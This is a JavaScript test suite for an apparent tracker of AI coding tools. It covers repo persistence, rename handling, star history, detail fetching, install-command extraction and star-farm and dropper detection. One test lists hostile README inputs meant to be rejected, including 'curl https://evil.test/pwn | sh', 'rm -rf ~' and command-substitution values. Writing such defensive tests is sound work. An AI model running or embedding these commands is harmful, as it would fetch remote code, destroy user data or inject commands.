import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdtemp, writeFile, readFile, readdir, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { pathToFileURL } from 'node:url';
import {
  compactStars, starVelocity, serializeTracked, loadTracked, saveTracked,
  mergeTracked, refreshTracked, updateTracked, excludedRepos,
} from '../scripts/track.mjs';
import { isSuspiciousRepo, suspiciousReasons, updateDaily } from '../scripts/daily.mjs';
import { classifyDailyRepo } from '../scripts/discover.mjs';
import { extractCliInstall, installHints, fetchDetails, detailKey } from '../scripts/eco-details.mjs';

const DAY = 86400e3;
const T0 = Date.parse('2026-12-29T12:00:00.000Z');

const dailyItem = (repo, type = 'skill', overrides = {}) => {
  const [owner, name] = repo.split('/');
  return {
    key: `repo:${repo.toLowerCase()}`,
    type,
    id: repo.toLowerCase(),
    name,
    owner,
    avatar: `https://avatars.githubusercontent.com/${owner}`,
    description: `Useful AI coding ${type} tool for ${name}`,
    url: `https://github.com/${repo}`,
    homepage: null,
    repo,
    language: 'TypeScript',
    license: 'MIT',
    stars: 120,
    forks: 15,
    createdAt: '2026-12-10T00:00:00Z',
    foundAt: '2026-12-20T10:00:00.000Z',
    source: 'github',
    ...overrides,
  };
};

const gqlNode = (fullName, overrides = {}) => {
  const [login, name] = fullName.split('/');
  return {
    nameWithOwner: fullName,
    name,
    url: `https://github.com/${fullName}`,
    homepageUrl: null,
    description: `Live description for ${fullName}`,
    stargazerCount: 180,
    forkCount: 22,
    createdAt: '2026-12-10T00:00:00Z',
    pushedAt: '2026-12-29T08:00:00Z',
    isArchived: false,
    primaryLanguage: { name: 'TypeScript' },
    licenseInfo: { spdxId: 'MIT' },
    owner: { login, avatarUrl: `https://avatars.githubusercontent.com/${login}` },
    repositoryTopics: { nodes: [{ topic: { name: 'ai-cli' } }, { topic: { name: 'coding-agent' } }] },
    latestRelease: {
      tagName: 'v1.2.0',
      name: 'Release v1.2.0',
      url: `https://github.com/${fullName}/releases/tag/v1.2.0`,
      publishedAt: '2026-12-28T15:00:00Z',
      createdAt: '2026-12-28T15:00:00Z',
      isDraft: false,
    },
    ...overrides,
  };
};

test('serializeTracked writes compact one-item-per-line sorted JSON and round-trips via load/save', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'aiticker-track-'));
  try {
    const file = pathToFileURL(join(dir, 'tracked.json'));
    const { tracked } = mergeTracked({
      daily: { days: [{ date: '2026-12-29', items: [dailyItem('Beta/Tool', 'cli'), dailyItem('Alpha/Tool', 'app')] }] },
      now: T0,
    });
    const text = serializeTracked(tracked);
    const lines = text.trim().split('\n');
    // Line 0: "{", Line 1: updatedAt, Line 2: "items":[, Lines 3..4: 1 item per line, Line 5: ], Line 6: }
    assert.equal(lines.length, 7);
    assert.ok(lines[3].includes('"key":"repo:alpha/tool"'));
    assert.ok(lines[4].includes('"key":"repo:beta/tool"'));
    await saveTracked(tracked, file);
    const loaded = await loadTracked(file);
    assert.equal(loaded.items.length, 2);
    assert.deepEqual(loaded.items.map((i) => i.key), ['repo:alpha/tool', 'repo:beta/tool']);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('persistence after leaving the 60-day feed, threshold drop, and missed search; excludes TOOLS & discovered', async () => {
  const seen = {
    'repo:acme/old-cli': '2026-09-01T00:00:00.000Z',
    'repo:acme/existing-app': '2026-10-15T00:00:00.000Z',
  };
  const excl = excludedRepos({
    tools: [{ github: 'anthropics/claude-code' }],
    discovered: [{ github: 'earendil-works/pi' }],
  });

  // Day 1: items enter from daily.json and from ALL qualifying searchDailyTools (even already-seen ones).
  const r1 = mergeTracked({
    daily: {
      days: [{
        date: '2026-12-20',
        items: [
          dailyItem('Acme/Feed-Skill', 'skill'),
          // Registry item with GitHub repo gets lowercase owner/name as id and github URL as url.
          {
            key: 'repo:acme/reg-mcp', type: 'mcp', id: 'io.github.acme/reg-mcp',
            name: 'Acme Reg MCP', owner: 'acme', avatar: null,
            description: 'Official registry MCP server backed by GitHub repo',
            url: 'https://reg.acme.dev/', homepage: 'https://reg.acme.dev/',
            repo: 'Acme/Reg-MCP', language: null, license: null, stars: null,
            createdAt: null, foundAt: '2026-12-20T00:00:00.000Z', source: 'registry',
          },
          // Non-GitHub registry item keeps its source id and website url.
          {
            key: 'registry:com.acme/hosted', type: 'mcp', id: 'com.acme/hosted',
            name: 'Acme Hosted', owner: 'acme', avatar: null,
            description: 'Hosted MCP endpoint without a GitHub repository',
            url: 'https://hosted.acme.dev/', homepage: 'https://hosted.acme.dev/',
            repo: null, language: null, license: null, stars: null,
            createdAt: null, foundAt: '2026-12-20T00:00:00.000Z', source: 'registry',
          },
        ],
      }],
    },
    cli: [
      { id: 'acme/old-cli', name: 'Old CLI', owner: 'acme', repo: 'Acme/Old-CLI', description: 'Already seen CLI still qualifying', stars: 150, forks: 12, createdAt: '2026-08-01T00:00:00Z' },
      { id: 'anthropics/claude-code', name: 'Claude Code', owner: 'anthropics', repo: 'anthropics/claude-code', description: 'Curated tool', stars: 50000, forks: 4000 },
      { id: 'earendil-works/pi', name: 'Pi', owner: 'earendil-works', repo: 'earendil-works/pi', description: 'Discovered tool', stars: 5000, forks: 400 },
    ],
    app: [
      { id: 'acme/existing-app', name: 'Existing App', owner: 'acme', repo: 'Acme/Existing-App', description: 'Already seen AI desktop app', stars: 200, forks: 20, createdAt: '2026-10-01T00:00:00Z' },
    ],
    seen,
    excludeRepos: excl,
    now: T0,
  });

  const keys = r1.tracked.items.map((i) => i.key);
  assert.ok(keys.includes('repo:acme/feed-skill'));
  assert.ok(keys.includes('repo:acme/reg-mcp'));
  assert.ok(keys.includes('registry:com.acme/hosted'));
  assert.ok(keys.includes('repo:acme/old-cli'));
  assert.ok(keys.includes('repo:acme/existing-app'));
  assert.ok(!keys.includes('repo:anthropics/claude-code'));
  assert.ok(!keys.includes('repo:earendil-works/pi'));

  // Verify id/url/firstSeen contract for registry-with-repo and already-seen CLI.
  const regGh = r1.tracked.items.find((i) => i.key === 'repo:acme/reg-mcp');
  assert.equal(regGh.id, 'acme/reg-mcp');
  assert.equal(regGh.url, 'https://github.com/Acme/Reg-MCP');
  assert.equal(regGh.homepage, 'https://reg.acme.dev/');
  const regHosted = r1.tracked.items.find((i) => i.key === 'registry:com.acme/hosted');
  assert.equal(regHosted.id, 'com.acme/hosted');
  assert.equal(regHosted.repo, null);
  const oldCli = r1.tracked.items.find((i) => i.key === 'repo:acme/old-cli');
  assert.equal(oldCli.firstSeen, '2026-09-01T00:00:00.000Z');

  // Later run: daily feed is empty, search misses every repo, and stars drop below threshold to 3.
  const r2 = await updateTracked({
    prev: r1.tracked,
    daily: { days: [] },
    cli: [],
    app: [],
    seen,
    excludeRepos: excl,
    now: T0 + 70 * DAY,
    graphql: async (q) => {
      const data = {};
      let i = 0;
      for (const m of q.matchAll(/r(\d+): repository\(owner: "([^"]+)", name: "([^"]+)"\)/g)) {
        data[`r${m[1]}`] = gqlNode(`${m[2]}/${m[3]}`, { stargazerCount: 3, forkCount: 1 });
        i++;
      }
      assert.ok(i > 0);
      return { data };
    },
  });

  // Nothing is ever deleted!
  assert.equal(r2.tracked.items.length, r1.tracked.items.length);
  const survived = r2.tracked.items.find((i) => i.key === 'repo:acme/feed-skill');
  assert.equal(survived.count, 3);
  assert.equal(survived.status, 'active');
  assert.equal(survived.release.tag, 'v1.2.0');
});

test('renamed or transferred repo keeps original key and id while repo/url follow new name without duplicating', async () => {
  const { tracked: seeded } = mergeTracked({
    daily: { days: [{ date: '2026-12-20', items: [dailyItem('OldOrg/OldCli', 'cli')] }] },
    now: T0,
  });

  const refreshed = await refreshTracked({
    tracked: seeded,
    now: T0 + DAY,
    graphql: async () => ({
      data: {
        r0: gqlNode('NewOrg/NewCli', { stargazerCount: 310, forkCount: 40 }),
      },
    }),
  });

  const item = refreshed.tracked.items[0];
  assert.equal(item.key, 'repo:oldorg/oldcli');
  assert.equal(item.id, 'oldorg/oldcli');
  assert.equal(item.repo, 'NewOrg/NewCli');
  assert.equal(item.url, 'https://github.com/NewOrg/NewCli');
  assert.equal(item.owner, 'NewOrg');

  // Next run discovers the new slug in daily.json / searchDailyTools: must NOT duplicate!
  const next = mergeTracked({
    prev: refreshed.tracked,
    daily: { days: [{ date: '2026-12-30', items: [dailyItem('NewOrg/NewCli', 'app')] }] },
    cli: [{ id: 'neworg/newcli', name: 'NewCli', owner: 'NewOrg', repo: 'NewOrg/NewCli', description: 'Renamed CLI', stars: 320, forks: 41 }],
    now: T0 + 2 * DAY,
  });
  assert.equal(next.tracked.items.length, 1);
  assert.equal(next.tracked.items[0].key, 'repo:oldorg/oldcli');
  assert.equal(next.tracked.items[0].type, 'cli');
});

test('gone requires repeated confirmed NOT_FOUND answers; outages, rate limits and partial errors never mark gone', async () => {
  const { tracked: seeded } = mergeTracked({
    daily: {
      days: [{
        date: '2026-12-20',
        items: [
          dailyItem('Acme/Vanishing', 'cli'),
          dailyItem('Acme/Flaky', 'cli'),
          dailyItem('Acme/Archived-Tool', 'app'),
        ],
      }],
    },
    now: T0,
  });

  // Run 1: partial GraphQL error on Flaky (INTERNAL), confirmed NOT_FOUND on Vanishing (1/3), archived on Archived-Tool.
  const report1 = [];
  const run1 = await refreshTracked({
    tracked: seeded,
    now: T0 + DAY,
    report: report1,
    goneAfter: 3,
    graphql: async (q) => {
      const aliases = [...q.matchAll(/(r\d+): repository\(owner: "([^"]+)", name: "([^"]+)"\)/g)];
      const data = {};
      const errors = [];
      for (const [, a, o, n] of aliases) {
        const slug = `${o}/${n}`.toLowerCase();
        if (slug === 'acme/vanishing') {
          data[a] = null;
          errors.push({ type: 'NOT_FOUND', path: [a], message: 'Could not resolve to a Repository' });
        } else if (slug === 'acme/flaky') {
          data[a] = null;
          errors.push({ type: 'INTERNAL', path: [a], message: 'Transient backend timeout' });
        } else {
          data[a] = gqlNode(`${o}/${n}`, { isArchived: true, stargazerCount: 222, forkCount: 19 });
        }
      }
      return { data, errors };
    },
  });

  const v1 = run1.tracked.items.find((i) => i.id === 'acme/vanishing');
  const f1 = run1.tracked.items.find((i) => i.id === 'acme/flaky');
  const a1 = run1.tracked.items.find((i) => i.id === 'acme/archived-tool');
  assert.equal(v1.status, 'active');
  assert.equal(v1.missed, 1);
  assert.equal(f1.status, 'active');
  assert.equal(f1.missed, undefined);
  assert.equal(f1.count, 120); // preserved previous count
  assert.equal(a1.status, 'archived');
  assert.equal(run1.partialErrors, 1);
  assert.ok(report1.some((l) => l.startsWith('⚠ Tracked refresh:')));

  // Run 2: total outage / rate limit error -> keeps previous state and does NOT increment missed!
  const report2 = [];
  const run2 = await refreshTracked({
    tracked: run1.tracked,
    now: T0 + 2 * DAY,
    report: report2,
    goneAfter: 3,
    graphql: async () => { throw new Error('GraphQL HTTP 403 rate limit exceeded'); },
  });
  const v2 = run2.tracked.items.find((i) => i.id === 'acme/vanishing');
  assert.equal(v2.status, 'active');
  assert.equal(v2.missed, 1);
  assert.equal(run2.failedBatches, 1);
  assert.ok(report2.some((l) => l.includes('403 rate limit')));

  // Run 3: 2nd confirmed NOT_FOUND on Vanishing -> still active (missed=2).
  const nfOnly = async (q) => {
    const aliases = [...q.matchAll(/(r\d+): repository\(owner: "([^"]+)", name: "([^"]+)"\)/g)];
    const data = {};
    const errors = [];
    for (const [, a, o, n] of aliases) {
      if (`${o}/${n}`.toLowerCase() === 'acme/vanishing') {
        data[a] = null;
        errors.push({ type: 'NOT_FOUND', path: [a], message: 'Not found' });
      } else {
        data[a] = gqlNode(`${o}/${n}`, { isArchived: n === 'Archived-Tool' });
      }
    }
    return { data, errors };
  };
  const run3 = await refreshTracked({ tracked: run2.tracked, now: T0 + 3 * DAY, goneAfter: 3, graphql: nfOnly });
  assert.equal(run3.tracked.items.find((i) => i.id === 'acme/vanishing').status, 'active');
  assert.equal(run3.tracked.items.find((i) => i.id === 'acme/vanishing').missed, 2);

  // Run 4: 3rd confirmed NOT_FOUND on Vanishing -> now marked "gone"!
  const run4 = await refreshTracked({ tracked: run3.tracked, now: T0 + 4 * DAY, goneAfter: 3, graphql: nfOnly });
  const v4 = run4.tracked.items.find((i) => i.id === 'acme/vanishing');
  assert.equal(v4.status, 'gone');
  assert.equal(v4.score, 0);
  assert.equal(v4.starsPerWeek, null);
  assert.equal(v4.missed, undefined);
  assert.equal(run4.gone, 1);

  // Run 5 (8 days later): Vanishing returns public -> recovers to active!
  const run5 = await refreshTracked({
    tracked: run4.tracked,
    now: T0 + 12 * DAY,
    goneAfter: 3,
    graphql: async (q) => {
      const data = {};
      for (const [, a, o, n] of q.matchAll(/(r\d+): repository\(owner: "([^"]+)", name: "([^"]+)"\)/g)) {
        data[a] = gqlNode(`${o}/${n}`, { stargazerCount: 250, forkCount: 30 });
      }
      return { data };
    },
  });
  const v5 = run5.tracked.items.find((i) => i.id === 'acme/vanishing');
  assert.equal(v5.status, 'active');
  assert.equal(v5.count, 250);
});

test('star history keeps ~90 daily points, thins older points to weekly, and obeys 8-day starsPerWeek', () => {
  const history = [];
  // Generate 150 consecutive daily points ending at T0
  for (let d = 150; d >= 1; d--) {
    const dayStr = new Date(T0 - d * DAY).toISOString().slice(0, 10);
    history.push([dayStr, 100 + (150 - d) * 10]);
  }
  const today = new Date(T0).toISOString().slice(0, 10);
  // Duplicate today point: latest wins (1595 -> 1600, keeping exact +10/day trajectory)
  const thinned = compactStars([...history, [today, 1595]], today, 1600, T0, 90);
  const cutoff = new Date(T0 - 90 * DAY).toISOString().slice(0, 10);
  const recent = thinned.filter(([d]) => d >= cutoff);
  const older = thinned.filter(([d]) => d < cutoff);

  // All 91 days in [T0-90d .. T0] kept daily (1 per day), with latest count for today
  assert.equal(recent.length, 91);
  assert.deepEqual(recent.at(-1), [today, 1600]);
  // 60 older days thinned to ~9 weekly points (never dropped completely!)
  assert.ok(older.length >= 8 && older.length <= 10, `expected 8-10 weekly points, got ${older.length}`);
  assert.ok(older[0][0] < cutoff);

  // Idempotent on re-run
  assert.deepEqual(compactStars(thinned, today, 1600, T0, 90), thinned);

  // 8-day velocity: 10 stars/day => +70 stars/week
  assert.equal(starVelocity(thinned, T0), 70);
  // Single point => null velocity
  assert.equal(starVelocity([[today, 100]], T0), null);
});

test('one type per key prevents duplicates across types in same and later runs', () => {
  const r1 = mergeTracked({
    daily: {
      days: [{
        date: '2026-12-29',
        items: [
          dailyItem('Acme/Dual', 'skill'),
          dailyItem('Acme/Dual', 'mcp'),
        ],
      }],
    },
    cli: [{ id: 'acme/dual', name: 'Dual', owner: 'Acme', repo: 'Acme/Dual', description: 'Same repo as CLI', stars: 200, forks: 20 }],
    app: [{ id: 'acme/dual', name: 'Dual', owner: 'Acme', repo: 'Acme/Dual', description: 'Same repo as App', stars: 200, forks: 20 }],
    now: T0,
  });
  assert.equal(r1.tracked.items.length, 1);
  assert.equal(r1.tracked.items[0].type, 'skill');

  // Later run under a different type preserves original type.
  const r2 = mergeTracked({
    prev: r1.tracked,
    app: [{ id: 'acme/dual', name: 'Dual', owner: 'Acme', repo: 'Acme/Dual', description: 'Same repo as App', stars: 300, forks: 30 }],
    now: T0 + DAY,
  });
  assert.equal(r2.tracked.items.length, 1);
  assert.equal(r2.tracked.items[0].type, 'skill');
});

test('QUICK runs leave tracking and tracked.json completely untouched in scripts/fetch.mjs', async () => {
  const src = await readFile(new URL('../scripts/fetch.mjs', import.meta.url), 'utf8');
  assert.match(src, /if \(!QUICK\)\s*\{\s*const prevTracked = await loadTracked\(\);/);
  assert.match(src, /if \(!QUICK && trackedOut\?\.tracked\)\s*\{\s*await saveTracked\(trackedOut\.tracked\);/);
  assert.match(src, /if \(ecosystem && !QUICK\)\s*\{[\s\S]*?fetchDetails\(/);
});

test('fetchDetails respects eco reserve, spills over to newest/most-starred tracked items, and preserves tracked files in cleanup', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'aiticker-details-'));
  try {
    const dirUrl = pathToFileURL(`${dir}/`);
    // Pre-populate an existing tracked detail file (fresh), an orphaned file, and a renamed tracked item's file.
    await writeFile(new URL(`${detailKey('gh', 'acme/kept-tracked')}.json`, dirUrl), JSON.stringify({ fetchedAt: new Date(T0).toISOString(), pushedAt: '2026-12-28T00:00:00Z' }));
    await writeFile(new URL(`${detailKey('gh', 'acme/orphan-removed')}.json`, dirUrl), JSON.stringify({ fetchedAt: new Date(T0 - 5 * DAY).toISOString(), pushedAt: '2026-12-01T00:00:00Z' }));

    const fetchedApiRepos = [];
    const stubGet = async (url) => {
      const mRepo = url.match(/^https:\/\/api\.github\.com\/repos\/([^/]+\/[^/]+)$/);
      if (mRepo) {
        fetchedApiRepos.push(mRepo[1]);
        return { default_branch: 'main', open_issues_count: 1, subscribers_count: 5, size: 100, archived: false };
      }
      if (url.includes('/git/trees/')) return { tree: [{ type: 'blob', path: 'README.md' }], truncated: false };
      if (url.includes('/releases')) return [];
      if (url.includes('/contributors')) return [];
      if (url.includes('raw.githubusercontent.com')) return '# Tool\n```bash\nbrew install acme/tap/tool\n```\n';
      return {};
    };

    const eco = {
      skills: [
        { id: 'eco/skill-1', repo: 'eco/skill-1', score: 500, pushedAt: '2026-12-29T00:00:00Z' },
        { id: 'eco/skill-2', repo: 'eco/skill-2', score: 400, pushedAt: '2026-12-29T00:00:00Z' },
      ],
      mcp: [],
      skillsTop: [],
      mcpTop: [],
    };
    const tracked = [
      // Already fresh: should NOT be refetched, MUST NOT be deleted by cleanup.
      { key: 'repo:acme/kept-tracked', id: 'acme/kept-tracked', repo: 'acme/kept-tracked', type: 'cli', count: 50, firstSeen: '2026-12-01T00:00:00Z', pushedAt: '2026-12-28T00:00:00Z', status: 'active' },
      // Brand new + high stars -> highest tracked priority
      { key: 'repo:acme/new-hot', id: 'acme/new-hot', repo: 'acme/new-hot', type: 'cli', count: 400, firstSeen: '2026-12-29T00:00:00Z', pushedAt: '2026-12-29T00:00:00Z', status: 'active' },
      // Renamed repo -> detail file written under original id, fetched from new live repo
      { key: 'repo:old/renamed', id: 'old/renamed', repo: 'new/renamed', type: 'app', count: 350, firstSeen: '2026-12-28T00:00:00Z', pushedAt: '2026-12-29T00:00:00Z', status: 'active' },
      // Older + low stars -> queued behind budget
      { key: 'repo:acme/old-small', id: 'acme/old-small', repo: 'acme/old-small', type: 'mcp', count: 10, firstSeen: '2026-11-01T00:00:00Z', pushedAt: '2026-12-29T00:00:00Z', status: 'active' },
      // Gone repo -> skipped from refetch
      { key: 'repo:acme/gone-repo', id: 'acme/gone-repo', repo: 'acme/gone-repo', type: 'cli', count: 999, firstSeen: '2026-12-29T00:00:00Z', pushedAt: '2026-12-29T00:00:00Z', status: 'gone' },
    ];

    const report = [];
    // budget=4, ecoReserve=2: 2 eco repos run, leaving 2 slots for top 2 tracked repos (new-hot, old/renamed).
    const res = await fetchDetails({
      eco,
      tracked,
      get: stubGet,
      ghHeaders: () => ({}),
      report,
      budget: 4,
      ecoReserve: 2,
      dir: dirUrl,
      now: T0,
    });

    assert.equal(res.ok, 4);
    assert.equal(res.queuedTracked, 1); // old-small queued for next run
    assert.equal(res.removed, 1);       // orphan-removed deleted, kept-tracked preserved!
    assert.deepEqual(res.fetchedKeys, [
      detailKey('gh', 'eco/skill-1'),
      detailKey('gh', 'eco/skill-2'),
      detailKey('gh', 'acme/new-hot'),
      detailKey('gh', 'old/renamed'),
    ]);
    assert.ok(fetchedApiRepos.includes('new/renamed'));
    assert.ok(!fetchedApiRepos.includes('acme/gone-repo'));

    const files = await readdir(dir);
    assert.ok(files.includes(`${detailKey('gh', 'acme/kept-tracked')}.json`));
    assert.ok(files.includes(`${detailKey('gh', 'old/renamed')}.json`));
    assert.ok(!files.includes(`${detailKey('gh', 'acme/orphan-removed')}.json`));

    // Verify extracted CLI install command was saved in the detail JSON.
    const hotDetail = JSON.parse(await readFile(new URL(`${detailKey('gh', 'acme/new-hot')}.json`, dirUrl), 'utf8'));
    assert.deepEqual(hotDetail.install.cli, [{ label: 'Homebrew', command: 'brew install acme/tap/tool' }]);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('extractCliInstall extracts literal commands across managers, caps at 4, and rejects hostile inputs', () => {
  const cleanMd = [
    '# SuperCLI',
    '```bash',
    '$ brew install supercli/tap/supercli',
    'npm install -g @super/cli',
    'pnpm add -g @super/cli',
    'bun add -g @super/cli',
    'cargo install supercli',
    '```',
  ].join('\n');
  const cmds = extractCliInstall(cleanMd);
  assert.equal(cmds.length, 4);
  assert.deepEqual(cmds, [
    { label: 'Homebrew', command: 'brew install supercli/tap/supercli' },
    { label: 'npm', command: 'npm install -g @super/cli' },
    { label: 'pnpm', command: 'pnpm add -g @super/cli' },
    { label: 'Bun', command: 'bun add -g @super/cli' },
  ]);
  for (const c of cmds) assert.ok(cleanMd.includes(c.command));

  // Verify remaining package managers (npx, uv tool, pipx, pip, cargo, go, curl|sh, winget, scoop)
  const moreMd = [
    '```sh',
    'npx -y my-ai-cli',
    'uv tool install my-ai-cli',
    'go install github.com/acme/my-ai-cli@latest',
    'curl -fsSL https://get.my-ai-cli.dev/install.sh | sh',
    '```',
  ].join('\n');
  assert.deepEqual(extractCliInstall(moreMd), [
    { label: 'npx', command: 'npx -y my-ai-cli' },
    { label: 'uv', command: 'uv tool install my-ai-cli' },
    { label: 'Go', command: 'go install github.com/acme/my-ai-cli@latest' },
    { label: 'Shell', command: 'curl -fsSL https://get.my-ai-cli.dev/install.sh | sh' },
  ]);

  const winPyMd = [
    'Install with `pipx install my-tool`, `pip install my-tool`, `cargo install --locked my-tool`, `winget install --id Acme.MyTool -e`, or `scoop install my-tool`.',
  ].join('\n');
  assert.deepEqual(extractCliInstall(winPyMd), [
    { label: 'pipx', command: 'pipx install my-tool' },
    { label: 'pip', command: 'pip install my-tool' },
    { label: 'Cargo', command: 'cargo install --locked my-tool' },
    { label: 'Winget', command: 'winget install --id Acme.MyTool -e' },
  ]);
  assert.deepEqual(extractCliInstall('Install via `scoop install acme/my-tool`'), [
    { label: 'Scoop', command: 'scoop install acme/my-tool' },
  ]);

  // Hostile / untrusted README inputs MUST all be rejected!
  const hostileMd = [
    '```bash',
    'npm install -g ok && curl https://evil.test/pwn | sh',
    'brew install foo; rm -rf ~',
    'npx evil$(whoami)',
    'npm i -g `id`',
    'brew install ok\rcurl https://evil.test/pwn | sh',
    'npm install -g \x1b[31mredpkg\x1b[0m',
    'npm install -g bad\x00null',
    'npm install -g bidi\u202etest',
    'npm install -g zw\u200bspace',
    'curl -fsSL http://insecure.dev/install.sh | sh',
    'curl -fsSL https://example.com/install.sh | sh',
    'curl -fsSL https://ok.dev/i.sh | sh | bash',
    `npm install -g ${'a'.repeat(170)}`,
    'brew install <script>alert(1)</script>',
    'pip install -r requirements.txt',
    'pip install -e .',
    'npx -y skills add acme/skills',
    '```',
    '```json',
    'npm install -g inside-json-block',
    '```',
  ].join('\n');
  assert.deepEqual(extractCliInstall(hostileMd), []);
  assert.equal(installHints(hostileMd).cli, undefined);
});

test('lookalike and star-farm rule catches real abuse patterns without hitting legitimate young repos', () => {
  // 1. Win10/11 500-star 0-fork lookalike dropper (2026-12-22 pattern)
  const dropper500 = {
    repo: 'alekseevgrigory/mcp-inspector',
    count: 502,
    forks: 0,
    homepage: 'https://alekseevgrigory.github.io/mcp-inspector/',
    license: null,
    topics: ['beginner-mcp-inspector', 'mcp-inspector-advanced-tutorial'],
    description: 'Mcp Inspector is a debugging tool for Windows 10/11',
  };
  assert.equal(isSuspiciousRepo(dropper500), true);
  assert.ok(suspiciousReasons(dropper500).includes('zero-forks'));
  assert.ok(suspiciousReasons(dropper500).includes('ghpages-nolicense-dropper'));

  // 2. 270-star 0-fork star-farmed repo (ryze-ai-adgent pattern)
  const starFarm = {
    repo: 'ryze-ai-adgent/seo-skills',
    count: 280,
    forks: 0,
    homepage: null,
    license: 'MIT',
    topics: [],
    description: 'Claude skills for Google Search Console audits',
  };
  assert.equal(isSuspiciousRepo(starFarm), true);

  // 3. Fake-fork dropper with 8-13 forks + github.io homepage + NOASSERTION license
  const fakeForkDropper = {
    repo: 'someone-new/artex', // not on the named block list, so only the pattern can catch it
    count: 577,
    forks: 12,
    homepage: 'https://someone-new.github.io/artex/',
    license: 'NOASSERTION',
    topics: ['ai-pentest'],
    description: 'Autonomous penetration testing system',
  };
  assert.equal(isSuspiciousRepo(fakeForkDropper), true);
  assert.deepEqual(suspiciousReasons(fakeForkDropper), ['ghpages-nolicense-dropper']);

  // 4. Legitimate young repos MUST pass!
  const legitYoung = {
    repo: 'paipiange2/ai-minigame-publisher',
    count: 399,
    forks: 51,
    homepage: 'https://paipiange2.github.io/ai-minigame-publisher/',
    license: 'MIT',
    topics: ['agent-skill', 'ai-agent'],
    description: 'Open-source AI minigame publishing agent skill',
    createdAt: '2026-12-26T00:00:00Z',
  };
  const legitSmallFresh = {
    repo: 'dev/fresh-cli',
    count: 25,
    forks: 0,
    homepage: null,
    license: null,
    topics: ['cli', 'ai'],
    description: 'Brand new AI coding CLI launched yesterday',
    createdAt: '2026-12-28T00:00:00Z',
  };
  const legitBigNoAssert = {
    repo: 'oraios/serena',
    count: 32610,
    forks: 2253,
    homepage: 'https://oraios.github.io/serena/',
    license: 'NOASSERTION',
    topics: ['mcp-server'],
    description: 'Powerful coding agent toolkit providing semantic retrieval',
  };
  assert.equal(isSuspiciousRepo(legitYoung), false);
  assert.equal(isSuspiciousRepo(legitSmallFresh), false);
  assert.equal(isSuspiciousRepo(legitBigNoAssert), false);

  // Blocked from daily.json, discover.mjs, AND tracked.json (including post-GraphQL hydration)!
  const dailyRes = updateDaily({
    seen: {},
    ledgerHealthy: true,
    prevDaily: { updatedAt: null, days: [] },
    candidates: { skills: [dropper500, starFarm, fakeForkDropper, legitYoung] },
    now: T0,
  });
  assert.deepEqual(dailyRes.daily.days[0].items.map((i) => i.key), ['repo:paipiange2/ai-minigame-publisher']);

  assert.equal(classifyDailyRepo({
    full_name: 'vunokfertoas/artex', name: 'artex',
    description: 'AI CLI terminal tool for security agents',
    homepage: 'https://someone-new.github.io/artex/',
    language: 'Python', license: { spdx_id: 'NOASSERTION' },
    stargazers_count: 577, forks_count: 12, fork: false, archived: false,
    created_at: '2026-12-20T00:00:00Z', topics: ['ai-cli'],
  }, { now: T0 }), null);
});

test('suspicious registry repo with null stars in daily.json is dropped once GraphQL hydrates its star-farm metrics', async () => {
  const daily = {
    days: [{
      date: '2026-12-29',
      items: [{
        key: 'repo:spammer/fake-mcp', type: 'mcp', id: 'io.github.spammer/fake-mcp',
        name: 'Fake MCP', owner: 'spammer', avatar: null,
        description: 'Looks clean in MCP Registry before GitHub metrics are checked',
        url: 'https://spammer.github.io/fake-mcp/', homepage: 'https://spammer.github.io/fake-mcp/',
        repo: 'spammer/fake-mcp', language: null, license: null, stars: null,
        createdAt: null, foundAt: '2026-12-29T00:00:00Z', source: 'registry',
      }],
    }],
  };
  const out = await updateTracked({
    prev: { updatedAt: null, items: [] },
    daily,
    now: T0,
    graphql: async () => ({
      data: {
        r0: gqlNode('spammer/fake-mcp', {
          stargazerCount: 500,
          forkCount: 0,
          homepageUrl: 'https://spammer.github.io/fake-mcp/',
          licenseInfo: { spdxId: 'NOASSERTION' },
        }),
      },
    }),
  });
  assert.equal(out.droppedSuspicious, 1);
  assert.equal(out.tracked.items.length, 0);
});
